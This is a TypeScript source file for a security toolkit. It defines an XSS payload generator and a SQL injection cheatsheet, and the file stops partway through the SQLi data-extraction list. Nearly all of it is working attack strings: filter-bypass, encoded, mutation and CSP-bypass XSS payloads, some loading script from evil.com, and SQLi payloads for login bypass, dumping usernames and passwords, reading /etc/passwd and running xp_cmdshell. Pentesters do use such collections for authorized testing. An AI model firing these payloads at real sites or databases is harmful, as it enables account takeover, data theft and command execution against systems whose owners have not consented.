/**
 * Security Toolkit - Tool definitions
 * Payload generators, cheatsheets, and security testing utilities
 * 
 * DISCLAIMER: These tools are for authorized security testing only.
 * Only use on systems you own or have explicit permission to test.
 */

import { Tool } from '@/core/types';
import { S, N, wrapTool } from '@/core/helpers';
import { cheatsheetResult, type CheatsheetSection } from '@/core/presentation';

export const securityTools: Tool[] = [
    // =================XSS PAYLOADS=================
    {
        primaryInput: 'payload', inputKind: 'text',
        execution: 'worker',
        manualByDefault: true,
        id: 'xss-payload-generator',
        name: 'XSS Payload Generator',
        description: 'Generate XSS test payloads with various encodings (for authorized testing)',
        category: 'security',
        keywords: ['xss', 'payload', 'cross-site', 'scripting', 'injection', 'security', 'test'],
        recipeCompatible: false,
        inputs: [
            { name: 'payload', type: 'text', label: 'Custom Payload', placeholder: 'alert(1)', defaultValue: 'alert(1)' },
            {
                name: 'type',
                type: 'select',
                label: 'Payload Type',
                defaultValue: 'basic',
                options: [
                    { label: 'Basic Payloads', value: 'basic' },
                    { label: 'Event Handlers', value: 'event' },
                    { label: 'Encoded Variants', value: 'encoded' },
                    { label: 'Filter Bypass', value: 'bypass' },
                    { label: 'DOM XSS Sinks', value: 'dom' },
                    { label: 'Framework Specific', value: 'framework' },
                    { label: 'Polyglots', value: 'polyglot' },
                    { label: 'Mutation XSS (mXSS)', value: 'mxss' },
                    { label: 'CSP Bypass', value: 'csp' },
                    { label: 'All Types', value: 'all' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const payload = S(inputs.payload) || 'alert(1)';
            const type = S(inputs.type, 'basic');

            const basicPayloads = [
                `<script>${payload}</script>`,
                `<script src=//evil.com/x.js></script>`,
                `<img src=x onerror="${payload}">`,
                `<img src=x onerror=${payload}>`,
                `<svg onload="${payload}">`,
                `<svg/onload="${payload}">`,
                `<body onload="${payload}">`,
                `<iframe src="javascript:${payload}">`,
                `<iframe srcdoc="<script>${payload}</script>">`,
                `<object data="javascript:${payload}">`,
                `<embed src="javascript:${payload}">`,
                `<math><maction actiontype="statusline#${payload}">`,
                `<math href="javascript:${payload}">click</math>`,
                `<input type="image" src=x onerror="${payload}">`,
                `<video src=x onerror="${payload}">`,
                `<audio src=x onerror="${payload}">`,
                `<source src=x onerror="${payload}">`,
                `<style>@import'javascript:${payload}'</style>`,
                `<style>@import url("javascript:${payload}");</style>`,
                `<table background="javascript:${payload}">`,
                `<link rel="stylesheet" href="javascript:${payload}">`,
                `<base href="javascript:${payload}//">`,
                `<meta http-equiv="refresh" content="0;url=javascript:${payload}">`,
                `<form action="javascript:${payload}"><input type=submit></form>`,
                `<button formaction="javascript:${payload}">click</button>`,
                `<input formaction="javascript:${payload}" type="submit">`,
                `<details open ontoggle="${payload}">`,
                `<marquee onstart="${payload}">`,
                `<template><script>${payload}</script></template>`,
                `<noscript><p title="</noscript><img src=x onerror=${payload}>">`,
                `<xmp><script>${payload}</script></xmp>`,
                `<plaintext><script>${payload}</script>`,
                `<textarea><script>${payload}</script></textarea>`,
                `<title><script>${payload}</script></title>`,
                `<select onfocus="${payload}" autofocus>`,
                `<keygen onfocus="${payload}" autofocus>`,
                `<isindex action="javascript:${payload}">`,
            ];

            const eventPayloads = [
                `<div onmouseover="${payload}">hover</div>`,
                `<input onfocus="${payload}" autofocus>`,
                `<xss onfocus="${payload}" autofocus tabindex=1>`,
                `<marquee onstart="${payload}">`,
                `<video><source onerror="${payload}">`,
                `<details open ontoggle="${payload}">`,
                `<details ontoggle="${payload}">`,
                `<select onfocus="${payload}" autofocus>`,
                `<textarea onfocus="${payload}" autofocus>`,
                `<keygen onfocus="${payload}" autofocus>`,
                `<body onpageshow="${payload}">`,
                `<body onfocus="${payload}" tabindex=1>`,
                `<frameset onload="${payload}">`,
                `<applet onload="${payload}">`,
                `<img src=x onloadstart="${payload}">`,
                `<input onblur="${payload}" autofocus><input autofocus>`,
                `<body onresize="${payload}">`,
                `<body onhashchange="${payload}">`,
                `<body onscroll="${payload}">`,
                `<form><button formaction="javascript:${payload}">click`,
                `<isindex action="javascript:${payload}">`,
                `<xss onclick="${payload}">click</xss>`,
                `<style>@keyframes x{}</style><xss style="animation-name:x" onanimationstart="${payload}">`,
                `<style>@keyframes x{}</style><xss style="animation-name:x" onanimationend="${payload}">`,
                `<style>@keyframes x{}</style><xss style="animation-name:x" onanimationiteration="${payload}">`,
                `<xss onpointerover="${payload}" style="display:block;width:100px;height:100px">`,
                `<xss onpointerenter="${payload}" style="display:block;width:100px;height:100px">`,
                `<xss onpointerdown="${payload}" style="display:block;width:100px;height:100px">`,
                `<xss onpointerup="${payload}" style="display:block;width:100px;height:100px">`,
                `<xss oncontextmenu="${payload}" style="display:block;width:100px;height:100px">`,
                `<input type=hidden oncontentvisibilityautostatechange="${payload}" style=content-visibility:auto>`,
                `<xss oncontentvisibilityautostatechange="${payload}" style=display:block;content-visibility:auto>`,
                `<input type=hidden id=x onbeforematch="${payload}" hidden=until-found>`,
                `<xss onscrollend="${payload}" style="display:block;overflow:auto;border:1px dashed;width:200px;height:50px"><br><br><br><br><br><span id=x>test</span></xss>`,
                `<xss onsecuritypolicyviolation="${payload}">XSS</xss>`,
                `<xss onbeforetoggle="${payload}" popover>toggle</xss>`,
                `<xss ontoggle="${payload}" popover>toggle</xss>`,
                `<body onmessage="${payload}">`,
                `<body onpopstate="${payload}">`,
                `<body onpagehide="${payload}">`,
                `<body onbeforeunload="${payload}">`,
                `<xss ontransitionend="${payload}" style="transition:color 1s">`,
                `<xss onwebkitanimationend="${payload}" style="animation:x 1s">`,
                `<xss onwheel="${payload}" style="display:block;width:100px;height:100px">`,
                `<xss ondrag="${payload}" draggable=true>drag</xss>`,
                `<xss ondrop="${payload}">drop</xss>`,
                `<xss onpaste="${payload}">paste</xss>`,
                `<xss oncopy="${payload}">copy</xss>`,
                `<xss oncut="${payload}">cut</xss>`,
                `<xss onauxclick="${payload}">click</xss>`,
                `<xss onbeforeinput="${payload}">input</xss>`,
                `<xss oninvalid="${payload}">invalid</xss>`,
                `<xss onsearch="${payload}">search</xss>`,
                `<xss onselectionchange="${payload}">select</xss>`,
            ];

            const encodedPayloads = [
                `<script>${payload.split('').map(c => `&#${c.charCodeAt(0)};`).join('')}</script>`,
                `<script>${payload.split('').map(c => `&#x${c.charCodeAt(0).toString(16)};`).join('')}</script>`,
                `<img src=x onerror="${encodeURIComponent(payload).replace(/[()'!*]/g, c => '%' + c.charCodeAt(0).toString(16).toUpperCase())}">`,
                `<img src=x onerror="${encodeURIComponent(encodeURIComponent(payload).replace(/[()'!*]/g, c => '%' + c.charCodeAt(0).toString(16).toUpperCase()))}">`,
                `<svg onload="${btoa(payload)}"><!-- Base64 -->`,
                `<script>eval(atob('${btoa(payload)}'))</script>`,
                `\\u003cscript\\u003e${payload}\\u003c/script\\u003e`,
                `<script>${payload.split('').map(c => '\\x' + c.charCodeAt(0).toString(16).padStart(2, '0')).join('')}</script>`,
                `%3Cscript%3E${payload}%3C/script%3E`,
                `%253Cscript%253E${payload}%253C/script%253E`,
                `<script>\\u0061\\u006c\\u0065\\u0072\\u0074(1)</script>`,
                `<img src=x onerror="&#97;&#108;&#101;&#114;&#116;(1)">`,
                `<img src=x onerror="&#x61;&#x6C;&#x65;&#x72;&#x74;(1)">`,
                `<svg/onload=\\u0061lert(1)>`,
                `<img src=x onerror="eval(String.fromCharCode(97,108,101,114,116,40,49,41))">`,
                `<script>eval('\\x61\\x6c\\x65\\x72\\x74\\x28\\x31\\x29')</script>`,
                `<svg onload="&#x61;&#x6C;&#x65;&#x72;&#x74;(1)">`,
                `<img src=x onerror="\\u0061\\u006c\\u0065\\u0072\\u0074(1)">`,
                `<script>\\u{61}\\u{6c}\\u{65}\\u{72}\\u{74}(1)</script>`,
                `<img src=x onerror="\\141\\154\\145\\162\\164(1)">`,
                `<style>@import '\\6a\\61\\76\\61\\73\\63\\72\\69\\70\\74:alert(1)';</style>`,
            ];

            const bypassPayloads = [
                `<ScRiPt>${payload}</sCrIpT>`,
                `<scr<script>ipt>${payload}</scr</script>ipt>`,
                `<img src="x" onerror="${payload}"//`,
                `<svg/onload="${payload}">`,
                `<img src=x onerror=${payload}>`,
                `<<script>script>${payload}<</script>/script>`,
                `<svg onload="${payload}"<!--`,
                `<script>/*<!--*/${payload}/*--></script>`,
                `<img/src=x onerror="${payload}">`,
                `<svg\tonload="${payload}">`,
                `<svg\ronload="${payload}">`,
                `<svg\nonload="${payload}">`,
                `<svg\fonload="${payload}">`,
                `<script>\\n${payload}\\n</script>`,
                `<img src=x:x onerror="${payload}">`,
                `<img src="x\`${payload}\`">`,
                `</title><script>${payload}</script>`,
                `</textarea><script>${payload}</script>`,
                `</style><script>${payload}</script>`,
                `</noscript><script>${payload}</script>`,
                `</xmp><script>${payload}</script>`,
                `</plaintext><script>${payload}</script>`,
                `<img """><script>${payload}</script>">`,
                `<a href="javascript&colon;${payload}">click</a>`,
                `<a href="java\tscript:${payload}">click</a>`,
                `<a href="java\nscript:${payload}">click</a>`,
                `<a href="jav&#x09;ascript:${payload}">click</a>`,
                `<a href="jav&#x0A;ascript:${payload}">click</a>`,
                `<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;${payload}">click</a>`,
                `<img src=x onerror="${payload}" onerror="${payload}">`,
                `<svg><script>${payload}</script></svg>`,
                `<svg><animate onbegin="${payload}" attributeName=x dur=1s>`,
                `<svg><set attributeName=x to=y onbegin="${payload}">`,
                `<math><mtext><script>${payload}</script></mtext></math>`,
                `<img src=1 href=1 onerror="${payload}">`,
                `<audio src=1 onerror="${payload}">`,
                `<video poster=javascript:${payload}>`,
                `<object data="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">`,
                `<embed src="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">`,
            ];

            const domPayloads = [
                `#<img src=x onerror=${payload}>`,
                `?q=<img src=x onerror=${payload}>`,
                `javascript:${payload}`,
                `document.write('<img src=x onerror=${payload}>')`,
                `element.innerHTML = '<img src=x onerror=${payload}>'`,
                `eval(location.hash.slice(1))`,
                `setTimeout('${payload}')`,
                `setInterval('${payload}',1000)`,
                `window.name = '<img src=x onerror=${payload}>'`,
                `postMessage({type:'xss',payload:'<img src=x onerror=${payload}>'},'*')`,
                `location = 'javascript:${payload}'`,
                `document.referrer = '<img src=x onerror=${payload}>'`,
                `localStorage.setItem('xss','<img src=x onerror=${payload}>')`,
                `sessionStorage.setItem('xss','<img src=x onerror=${payload}>')`,
                `document.cookie = 'xss=<img src=x onerror=${payload}>'`,
                `new Function('${payload}')()`,
                `location.hash = '<img src=x onerror=${payload}>'`,
                `document.body.insertAdjacentHTML('beforeend','<img src=x onerror=${payload}>')`,
                `document.write(decodeURIComponent(location.search.slice(3)))`,
                `$.html('<img src=x onerror=${payload}>')`,
            ];

            const frameworkPayloads = [
                `{{constructor.constructor('${payload}')()}}`,
                `{{$eval.constructor('${payload}')()}}`,
                `{{$on.constructor('${payload}')()}}`,
                `<div ng-app>{{constructor.constructor('${payload}')()}}</div>`,
                `{{_c.constructor('${payload}')()}}`,
                `<div v-html="'<img src=x onerror=${payload}>'"></div>`,
                `dangerouslySetInnerHTML={{__html:'<img src=x onerror=${payload}>'}}`,
                `[x](javascript:${payload})`,
                `![x](javascript:${payload})`,
                `[x](data:text/html,<script>${payload}</script>)`,
                '{{7*7}}',
                '${7*7}',
                '<%= 7*7 %>',
                '#{7*7}',
            ];

            const polyglotPayloads = [
                `jaVasCript:/*-/*\`/*'/*"/**/(/* */oNcliCk=${payload} )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=${payload}//>\\x3e`,
                `"><img src=x onerror=${payload}>`,
                `'"><svg/onload=${payload}>`,
                `javascript:${payload}//`,
                `"><script>${payload}</script>`,
                `</title><svg/onload=${payload}>`,
                `<!--<img src=x onerror=${payload}>-->`,
                '{{7*7}}${7*7}<%= 7*7 %>#{7*7}',
                `\\u003cscript\\u003e${payload}\\u003c/script\\u003e`,
                `"><details open ontoggle=${payload}>`,
                `'><iframe srcdoc="<script>${payload}</script>">`,
                `</script><script>${payload}</script>`,
            ];

            const mxssPayloads = [
                `<noscript><p title="</noscript><img src=x onerror=${payload}>">`,
                `<math><mtext><table><mglyph><style><!--</style><img title="--><img src=1 onerror=${payload}>">`,
                `<svg></p><style><a id="</style><img src=1 onerror=${payload}>">`,
                `<form><math><mtext></form><form><mglyph><style></math><img src onerror=${payload}>`,
                `<xmp><p title="</xmp><img src=x onerror=${payload}>">`,
                `<noembed><img src=x onerror=${payload}></noembed>`,
                `<noframes><img src=x onerror=${payload}></noframes>`,
                `<select><style><script>${payload}</script></style></select>`,
                `<table><style><script>${payload}</script></style></table>`,
                `<svg><p><style><g title="</style><img src=x onerror=${payload}>">`,
            ];

            const cspPayloads = [
                `<script src="https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.6.0/angular.min.js"></script><div ng-app ng-csp>{{constructor.constructor('${payload}')()}}</div>`,
                `<base href="https://evil.com/">`,
                `<script src="//evil.com/jsonp?callback=${payload}"></script>`,
                `<script src="https://evil.com/jsonp?callback=alert"></script>`,
                `<script nonce="NONCE">${payload}</script>`,
                `<script nonce="NONCE" src="//evil.com/x.js"></script>`,
                `<meta http-equiv="refresh" content="0;url=javascript:${payload}">`,
                `<a href="javascript:${payload}">click</a>`,
                `<iframe srcdoc="<script>${payload}</script>">`,
                `<object data="data:text/html,<script>${payload}</script>">`,
                `<embed src="data:text/html,<script>${payload}</script>">`,
                `<link rel="prefetch" href="//evil.com/x.js">`,
                `<link rel="dns-prefetch" href="//evil.com">`,
                `<img src=x onerror="${payload}">`,
                `<svg onload="${payload}">`,
            ];

            const typeLabels: Record<string, string> = {
                basic: 'Basic Payloads',
                event: 'Event Handlers',
                encoded: 'Encoded Variants',
                bypass: 'Filter Bypass',
                dom: 'DOM XSS Sinks',
                framework: 'Framework Specific',
                polyglot: 'Polyglots',
                mxss: 'Mutation XSS (mXSS)',
                csp: 'CSP Bypass',
                all: 'All Types',
            };

            const sections: CheatsheetSection[] = [];
            if (type === 'basic' || type === 'all') sections.push({ title: 'Basic Payloads', items: basicPayloads });
            if (type === 'event' || type === 'all') sections.push({ title: 'Event Handlers', items: eventPayloads });
            if (type === 'encoded' || type === 'all') sections.push({ title: 'Encoded Variants', items: encodedPayloads });
            if (type === 'bypass' || type === 'all') sections.push({ title: 'Filter Bypass', items: bypassPayloads });
            if (type === 'dom' || type === 'all') sections.push({ title: 'DOM XSS Sinks', items: domPayloads });
            if (type === 'framework' || type === 'all') sections.push({ title: 'Framework Specific', items: frameworkPayloads });
            if (type === 'polyglot' || type === 'all') sections.push({ title: 'Polyglots', items: polyglotPayloads });
            if (type === 'mxss' || type === 'all') sections.push({ title: 'Mutation XSS (mXSS)', items: mxssPayloads });
            if (type === 'csp' || type === 'all') sections.push({ title: 'CSP Bypass', items: cspPayloads });

            return cheatsheetResult('XSS Payload Generator', sections, {
                context: [
                    { label: 'Payload Type', value: typeLabels[type] ?? type },
                    { label: 'Injected Code', value: payload },
                ],
            });
        }, { label: 'XSS Payloads' }),
    },

    // =================SQL INJECTION=================
    {
        execution: 'worker',
        manualByDefault: true,
        id: 'sqli-cheatsheet',
        name: 'SQL Injection Cheatsheet',
        description: 'Common SQLi payloads organized by database type (for authorized testing)',
        category: 'security',
        keywords: ['sql', 'injection', 'sqli', 'database', 'payload', 'security', 'mysql', 'postgres'],
        informational: true,
        recipeCompatible: false,
        inputs: [
            {
                name: 'dbType',
                type: 'select',
                label: 'Database Type',
                defaultValue: 'generic',
                options: [
                    { label: 'Generic / Unknown', value: 'generic' },
                    { label: 'MySQL', value: 'mysql' },
                    { label: 'PostgreSQL', value: 'postgres' },
                    { label: 'MSSQL', value: 'mssql' },
                    { label: 'Oracle', value: 'oracle' },
                    { label: 'SQLite', value: 'sqlite' },
                ],
            },
            {
                name: 'category',
                type: 'select',
                label: 'Payload Category',
                defaultValue: 'auth-bypass',
                options: [
                    { label: 'Authentication Bypass', value: 'auth-bypass' },
                    { label: 'Fingerprinting', value: 'fingerprint' },
                    { label: 'Union-Based', value: 'union' },
                    { label: 'Column Enumeration', value: 'columns' },
                    { label: 'Error-Based', value: 'error' },
                    { label: 'Boolean Blind', value: 'boolean' },
                    { label: 'Time-Based Blind', value: 'time' },
                    { label: 'Data Extraction', value: 'extract' },
                    { label: 'File Read / Write', value: 'file' },
                    { label: 'Out-of-Band (OOB)', value: 'oob' },
                    { label: 'Privilege Escalation', value: 'privilege' },
                    { label: 'WAF Bypass', value: 'waf' },
                    { label: 'Second-Order', value: 'second-order' },
                    { label: 'Comment Tricks', value: 'comments' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const dbType = S(inputs.dbType, 'generic');
            const category = S(inputs.category, 'auth-bypass');

            const payloads: Record<string, Record<string, string[]>> = {
                'auth-bypass': {
                    'generic': [
                        "' OR '1'='1",
                        "' OR '1'='1'--",
                        "' OR '1'='1'/*",
                        "admin'--",
                        "' OR 1=1--",
                        "') OR ('1'='1",
                        "' OR ''='",
                        "1' OR '1'='1",
                        "' OR 1=1#",
                        "' OR 1=1 LIMIT 1--",
                        "' OR 'x'='x",
                        "\" OR \"1\"=\"1",
                        "\" OR \"\"=\"",
                        "' OR TRUE--",
                        "' OR 1--",
                        "admin' OR '1'='1",
                        "admin') OR ('1'='1",
                        "' OR 1=1 ORDER BY 1--",
                        "' OR 'a'='a'--",
                        "') OR 1=1--",
                        "' OR 1 LIKE 1--",
                        "' OR 1 BETWEEN 0 AND 2--",
                    ],
                    'mysql': ["' OR 1=1#", "admin'#", "' OR 1=1-- -", "' OR sleep(0)#", "') OR ('1'='1'#", "' OR '1'='1' #"],
                    'mssql': ["'; EXEC xp_cmdshell('dir')--", "' OR 1=1;--", "' OR 1=1 WAITFOR DELAY '0:0:0'--", "admin'--", "') OR ('1'='1'--"],
                    'postgres': ["'; SELECT version()--", "' OR 1=1::boolean--", "' OR TRUE--", "') OR ('1'='1'--", "' OR 1=1 LIMIT 1--"],
                    'oracle': ["' OR 1=1--", "' UNION SELECT NULL FROM dual--", "' OR '1'='1'--", "admin'--"],
                    'sqlite': ["' OR 1=1--", "' UNION SELECT sqlite_version()--", "' OR '1'='1'--", "admin'--"],
                },
                'fingerprint': {
                    'generic': [
                        "' AND @@version--",
                        "' AND version()--",
                        "' AND sqlite_version()--",
                        "' AND banner FROM v$version--",
                        "' AND 1=CONVERT(int,@@version)--",
                        "SELECT @@version",
                        "SELECT version()",
                        "SELECT banner FROM v$version",
                        "' UNION SELECT NULL,@@version--",
                    ],
                    'mysql': ["SELECT @@version", "SELECT version()", "SELECT @@hostname", "SELECT @@datadir", "SELECT user()", "SELECT database()", "SELECT @@version_comment", "SELECT @@global.sql_mode"],
                    'mssql': ["SELECT @@version", "SELECT SERVERPROPERTY('ProductVersion')", "SELECT @@SERVERNAME", "SELECT DB_NAME()", "SELECT SYSTEM_USER", "SELECT host_name()"],
                    'postgres': ["SELECT version()", "SELECT current_database()", "SELECT current_user", "SELECT inet_server_addr()", "SELECT pg_postmaster_start_time()"],
                    'oracle': ["SELECT banner FROM v$version", "SELECT * FROM v$version WHERE ROWNUM=1", "SELECT USER FROM dual", "SELECT SYS_CONTEXT('USERENV','DB_NAME') FROM dual", "SELECT global_name FROM global_name"],
                    'sqlite': ["SELECT sqlite_version()", "SELECT sql FROM sqlite_master", "SELECT name FROM sqlite_master WHERE type='table'"],
                },
                'union': {
                    'generic': [
                        "' UNION SELECT NULL--",
                        "' UNION SELECT NULL,NULL--",
                        "' UNION SELECT NULL,NULL,NULL--",
                        "' UNION SELECT 1,2,3--",
                        "' UNION SELECT username,password FROM users--",
                        "' UNION ALL SELECT 1,@@version--",
                        "' UNION ALL SELECT NULL,CONCAT(username,0x3a,password) FROM users--",
                        "' UNION SELECT 1,2,3,4,5,6,7,8,9,10--",
                        "' UNION SELECT NULL,NULL,NULL,NULL,NULL--",
                        "' UNION ALL SELECT table_name,NULL FROM information_schema.tables--",
                        "' UNION SELECT 1,group_concat(table_name) FROM information_schema.tables--",
                        "' UNION SELECT 1,table_name FROM information_schema.tables LIMIT 1 OFFSET 0--",
                        "' UNION SELECT 1,column_name FROM information_schema.columns WHERE table_name='users'--",
                        "' UNION SELECT 1,2,3 INTO OUTFILE '/tmp/x'--",
                        "' UNION SELECT NULL,LOAD_FILE('/etc/passwd')--",
                        "' UNION SELECT 1,2-- -",
                        "' UNION SELECT 1,2#",
                        "') UNION SELECT 1,2,3--",
                        "' UNION SELECT * FROM (SELECT 1)a JOIN (SELECT 2)b--",
                    ],
                    'mysql': ["' UNION SELECT table_name FROM information_schema.tables--", "' UNION SELECT group_concat(schema_name) FROM information_schema.schemata--", "' UNION SELECT 1,2,3,4-- -", "' UNION SELECT NULL,CONCAT_WS(0x3a,user(),database())--", "' UNION SELECT 1,@@version,3#"],
                    'mssql': ["' UNION SELECT name FROM sysobjects--", "' UNION SELECT 1,2,3--", "' UNION SELECT NULL,@@version--", "' UNION SELECT name FROM sys.databases--", "' UNION SELECT 1,2,3;--"],
                    'postgres': ["' UNION SELECT table_name FROM information_schema.tables--", "' UNION SELECT 1,2,3--", "' UNION SELECT NULL,version()--", "' UNION SELECT usename FROM pg_user--", "' UNION SELECT current_database()--"],
                    'oracle': ["' UNION SELECT table_name FROM all_tables--", "' UNION SELECT 1,2 FROM dual--", "' UNION SELECT banner FROM v$version WHERE ROWNUM=1--", "' UNION SELECT username FROM all_users--", "' UNION SELECT NULL,NULL FROM dual--"],
                    'sqlite': ["' UNION SELECT name FROM sqlite_master--", "' UNION SELECT sql FROM sqlite_master--", "' UNION SELECT 1,2,3--", "' UNION SELECT group_concat(name) FROM sqlite_master WHERE type='table'--"],
                },
                'columns': {
                    'generic': [
                        "' ORDER BY 1--",
                        "' ORDER BY 2--",
                        "' ORDER BY 3--",
                        "' ORDER BY 10--",
                        "' ORDER BY 100--",
                        "' GROUP BY 1--",
                        "' UNION SELECT NULL--",
                        "' UNION SELECT NULL,NULL--",
                        "' UNION SELECT NULL,NULL,NULL--",
                        "' UNION SELECT 1,2,3--",
                        "' UNION SELECT 'a','b','c'--",
                        "' AND 1=1 ORDER BY 1,2,3--",
                        "' UNION SELECT 1,2,3,4,5--",
                    ],
                    'mysql': ["' ORDER BY 1-- -", "' ORDER BY 10-- -", "' UNION SELECT 1,2,3#", "' UNION SELECT NULL,NULL,NULL#", "' PROCEDURE ANALYSE()--"],
                    'mssql': ["' ORDER BY 1--", "' ORDER BY 10--", "' UNION SELECT 1,2,3--", "' UNION SELECT NULL,NULL,NULL--"],
                    'postgres': ["' ORDER BY 1--", "' ORDER BY 10--", "' UNION SELECT 1,2,3--", "' UNION SELECT NULL,NULL,NULL--"],
                    'oracle': ["' ORDER BY 1--", "' ORDER BY 10--", "' UNION SELECT 1,2 FROM dual--", "' UNION SELECT NULL,NULL FROM dual--"],
                    'sqlite': ["' ORDER BY 1--", "' ORDER BY 10--", "' UNION SELECT 1,2,3--"],
                },
                'error': {
                    'generic': [
                        "' AND 1=CONVERT(int,(SELECT @@version))--",
                        "' AND EXTRACTVALUE(1,CONCAT(0x7e,version()))--",
                        "' AND 1=CAST((SELECT version()) AS int)--",
                        "' AND 1=UTL_INADDR.GET_HOST_ADDRESS((SELECT banner FROM v$version WHERE ROWNUM=1))--",
                        "' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT version()),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
                        "' AND 1=1 OR 1=CONVERT(int,@@version)--",
                        "' AND 1=(SELECT 1 FROM nonexistent)--",
                        "' AND updatexml(1,concat(0x7e,(SELECT version())),1)--",
                        "' AND extractvalue(1,concat(0x7e,(SELECT user())))--",
                        "' OR 1=1 AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT database()),0x3a,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
                        "' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--",
                        "' AND 1=1 AND 1/0--",
                    ],
                    'mysql': ["' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--", "' AND updatexml(1,concat(0x7e,(SELECT group_concat(table_name) FROM information_schema.tables)),1)--", "' AND extractvalue(1,concat(0x7e,(SELECT column_name FROM information_schema.columns LIMIT 1)))--", "' AND EXP(~(SELECT * FROM (SELECT version())a))--"],
                    'mssql': ["' AND 1=CONVERT(int,@@version)--", "' AND 1=CONVERT(int,(SELECT TOP 1 name FROM sysobjects))--", "' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--", "'; SELECT 1/0--"],
                    'postgres': ["' AND 1=CAST(version() AS int)--", "' AND 1=CAST((SELECT table_name FROM information_schema.tables LIMIT 1) AS int)--", "' AND 1=(SELECT 1 FROM generate_series(1,1))--"],
                    'oracle': ["' AND 1=UTL_INADDR.GET_HOST_ADDRESS((SELECT banner FROM v$version WHERE ROWNUM=1))--", "' AND 1=CTXSYS.DRITHSX.SN(1,(SELECT banner FROM v$version WHERE ROWNUM=1))--", "' AND 1=(SELECT UPPER(XMLType(CHR(60)||CHR(58)||(SELECT banner FROM v$version WHERE ROWNUM=1)||CHR(62))) FROM dual)--"],
                    'sqlite': ["' AND 1=ABS(-9223372036854775808)--", "' AND 1=(SELECT 1/0)--", "' AND 1=1 AND randomblob(-1)--"],
                },
                'boolean': {
                    'generic': [
                        "' AND 1=1--",
                        "' AND 1=2--",
                        "' AND 'a'='a'--",
                        "' AND 'a'='b'--",
                        "' AND SUBSTRING(@@version,1,1)='5'--",
                        "' AND ASCII(SUBSTRING((SELECT database()),1,1))>64--",
                        "' AND LENGTH(database())>0--",
                        "' AND (SELECT COUNT(*) FROM information_schema.tables)>0--",
                        "' AND 1=1 AND 'x'='x'--",
                        "' OR 1=1 AND 2=2--",
                        "' AND 1=(SELECT 1)--",
                    ],
                    'mysql': ["' AND (SELECT SUBSTRING(table_name,1,1) FROM information_schema.tables LIMIT 1)='a'--", "' AND ASCII(SUBSTR(database(),1,1))=116--", "' AND (SELECT COUNT(*) FROM information_schema.columns)>0--", "' AND SUBSTRING(@@version,1,1)='8'--"],
                    'mssql': ["' AND SUBSTRING((SELECT TOP 1 name FROM sysobjects),1,1)='a'--", "' AND ASCII(SUBSTRING(DB_NAME(),1,1))>64--", "' AND (SELECT COUNT(*) FROM information_schema.tables)>0--"],
                    'postgres': ["' AND SUBSTRING((SELECT version()),1,1)='P'--", "' AND ASCII(SUBSTRING(current_database(),1,1))>64--", "' AND (SELECT COUNT(*) FROM information_schema.tables)>0--"],
                    'oracle': ["' AND SUBSTR((SELECT banner FROM v$version WHERE ROWNUM=1),1,1)='O'--", "' AND ASCII(SUBSTR((SELECT USER FROM dual),1,1))>64--", "' AND (SELECT COUNT(*) FROM all_tables)>0--"],
                    'sqlite': ["' AND SUBSTR((SELECT sql FROM sqlite_master LIMIT 1),1,1)='C'--", "' AND ASCII(SUBSTR((SELECT sqlite_version()),1,1))>50--", "' AND (SELECT COUNT(*) FROM sqlite_master)>0--"],
                },
                'time': {
                    'generic': [
                        "' AND SLEEP(5)--",
                        "'; WAITFOR DELAY '0:0:5'--",
                        "'; SELECT pg_sleep(5)--",
                        "' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)--",
                        "' AND 1=randomblob(100000000)--",
                        "' OR SLEEP(5)--",
                        "' AND SLEEP(5) AND '1'='1'--",
                        "') AND SLEEP(5)--",
                        "' AND IF(1=1,SLEEP(5),0)--",
                        "' AND (SELECT 1 FROM (SELECT SLEEP(5))a)--",
                        "' AND SLEEP(5)#",
                        "';SELECT pg_sleep(5);--",
                    ],
                    'mysql': ["' AND SLEEP(5)--", "' AND BENCHMARK(10000000,SHA1('test'))--", "' AND IF(SUBSTRING(database(),1,1)='a',SLEEP(5),0)--", "' OR SLEEP(5)#", "' AND (SELECT SLEEP(5))--"],
                    'mssql': ["'; WAITFOR DELAY '0:0:5'--", "' AND 1=1; WAITFOR DELAY '0:0:5'--", "'; IF (1=1) WAITFOR DELAY '0:0:5'--"],
                    'postgres': ["'; SELECT pg_sleep(5)--", "' AND 1=(SELECT 1 FROM pg_sleep(5))--", "'; SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END--"],
                    'oracle': ["' AND DBMS_PIPE.RECEIVE_MESSAGE('a',5)='a'--", "' AND 1=DBMS_PIPE.RECEIVE_MESSAGE(CHR(97),5)--", "' AND 1=(SELECT COUNT(*) FROM ALL_USERS A,ALL_USERS B,ALL_USERS C)--"],
                    'sqlite': ["' AND 1=randomblob(100000000)--", "' AND 1=1 AND randomblob(100000000)--", "' AND (SELECT 1 FROM sqlite_master WHERE 1=1 AND 1=randomblob(100000000))--"],
                },
                'extract': {
                    'generic': [
                        "' UNION SELECT 1,group_concat(table_name) FROM information_schema.tables--",
                        "' UNION SELECT 1,group_concat(column_name) FROM information_schema.columns WHERE table_name='users'--",
                        "' UNION SELECT 1,group_concat(username,0x3a,password) FROM users--",
                        "' AND (SELECT table_name FROM information_schema.tables LIMIT 1)='x'--",
                        "' AND (SELECT column_name FROM information_schema.columns WHERE table_name='users' LIMIT 1)='x'--",
                        "' UNION SELECT 1,table_schema FROM information_schema.tables--",
                        "' UNION SELECT 1,table_name,column_name FROM information_schema.columns--",
                        "' AND SUBSTRING((SELECT password FROM users LIMIT 1),1,1)='a'--",
                        "' UNION SELECT 1,concat(table_name,0x3a,column_name) FROM information_schema.columns--",
